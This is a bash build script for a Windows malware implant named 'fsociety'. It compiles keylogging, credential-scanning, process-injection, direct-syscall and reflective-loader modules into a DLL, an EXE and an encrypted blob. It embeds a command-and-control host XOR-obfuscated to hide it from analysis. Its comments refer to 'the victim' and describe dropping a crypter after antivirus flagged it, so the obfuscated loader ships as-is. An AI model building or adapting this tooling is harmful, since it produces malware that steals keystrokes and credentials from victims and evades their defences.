#!/usr/bin/env bash
# Build the Windows payload (fsociety.dll + fsociety.exe + fsociety.enc)
# and embed the C2 address read from .env.
#
# .env stays on the build machine: the victim has nothing to configure. The
# address is passed to the compiler through -DFS_C2_HOST/-DFS_C2_PORT.
#
# Usage:
#   cp .env.example .env   # once, then edit C2_HOST
#   ./scripts/build_payload.sh
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"

if [[ ! -f .env ]]; then
    echo "[!] .env missing: copy .env.example to .env and set C2_HOST/C2_PORT." >&2
    exit 1
fi

set -a
# shellcheck disable=SC1091
source ./.env
set +a

: "${C2_HOST:?C2_HOST missing from .env}"
C2_PORT="${C2_PORT:-8080}"
FS_TRAFFIC_KEY="${FS_TRAFFIC_KEY:-}"

# Tolerate a .env edited on Windows (CRLF line endings).
C2_HOST="${C2_HOST%$'\r'}"
C2_PORT="${C2_PORT%$'\r'}"
FS_TRAFFIC_KEY="${FS_TRAFFIC_KEY%$'\r'}"

if [[ ! "$C2_PORT" =~ ^[0-9]+$ ]] || (( C2_PORT < 1 || C2_PORT > 65535 )); then
    echo "[!] invalid C2_PORT in .env: $C2_PORT" >&2
    exit 1
fi

CC="${CC:-x86_64-w64-mingw32-gcc}"

SRC=(
    implant/src/main.c
    implant/src/modules/keylog/keylog.c
    implant/src/modules/fivenine/fivenine_logic.c
    implant/src/modules/fivenine/fivenine.c
    implant/src/modules/fivenine/fivenine_os_win.c
    implant/src/modules/config/config.c
    implant/src/modules/handoff/handoff.c
    implant/src/modules/injection/injection.c
    implant/src/modules/whiterose/whiterose.c
    implant/src/modules/whiterose/wr_syscall.c
    implant/src/modules/whiterose/wr_syscall_stub.S
    implant/src/modules/loot/credscan.c
    common/src/xor.c
)
INC=(
    -Iimplant/include
    -Iimplant/src
    -Iimplant/src/modules/fivenine
    -Iimplant/src/modules/keylog
    -Iimplant/src/modules/config
    -Iimplant/src/modules/handoff
    -Iimplant/src/modules/injection
    -Iimplant/src/modules/whiterose
    -Icommon/include
)
LIBS=(-lwinhttp -ladvapi32 -luser32 -lshell32 -lntdll)

# Mandatory flags: see docs/CODE_STANDARDS.md.
STRICT_CFLAGS=(
    -std=c17 -Wall -Wextra -Werror -pedantic
    -Wshadow -Wconversion -Wsign-conversion
    -Wformat=2 -Wundef -Wstrict-prototypes
    -Wvla -Wcast-qual -Wpointer-arith -Wwrite-strings
    -D_WIN32_WINNT=0x0601
)

# The C2 host is embedded XOR-obfuscated (key 0x5A) so the address never
# appears in clear text in the binary. The implant decodes it at runtime.
C2_HOST_ENC="$(python3 -c 'import sys; print("".join(chr(ord(c) ^ 0x5A) for c in sys.argv[1]))' "$C2_HOST")"

# The traffic XOR key is embedded the same way; empty means no encryption.
FS_TRAFFIC_KEY_ENC="$(python3 -c 'import sys; print("".join(chr(ord(c) ^ 0x5A) for c in sys.argv[1]))' "$FS_TRAFFIC_KEY")"

CFG=(-DFS_C2_HOST_ENC="\"${C2_HOST_ENC}\"" -DFS_C2_PORT="${C2_PORT}" \
     -DFS_TRAFFIC_KEY_ENC="\"${FS_TRAFFIC_KEY_ENC}\"")

echo "[*] embedded C2: ${C2_HOST}:${C2_PORT}"
if [[ -n "$FS_TRAFFIC_KEY" ]]; then
    echo "[*] traffic XOR key embedded (encryption ON)"
else
    echo "[*] no traffic XOR key (plaintext)"
fi

# Generate the reflective-loader stub blob before compiling (injection.c
# includes the generated reflective_stub_blob.h).
python3 scripts/gen_reflective_stub.py

"$CC" -m64 -shared -DBUILD_DLL -s "${CFG[@]}" "${STRICT_CFLAGS[@]}" \
    -o fsociety.dll "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"
echo "[+] fsociety.dll"

"$CC" -m64 -mwindows -s "${CFG[@]}" "${STRICT_CFLAGS[@]}" \
    -o fsociety_raw.exe "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"

# The section crypter was removed (it was itself detected as
# DefenseEvasion.A!ml); the obfuscated loader is deployed as-is.
mv fsociety_raw.exe fsociety.exe
echo "[+] fsociety.exe (obfuscated, not packed)"

python3 encrypt.py
echo "[+] fsociety.enc"
sha256sum fsociety.exe fsociety.enc fsociety.dll
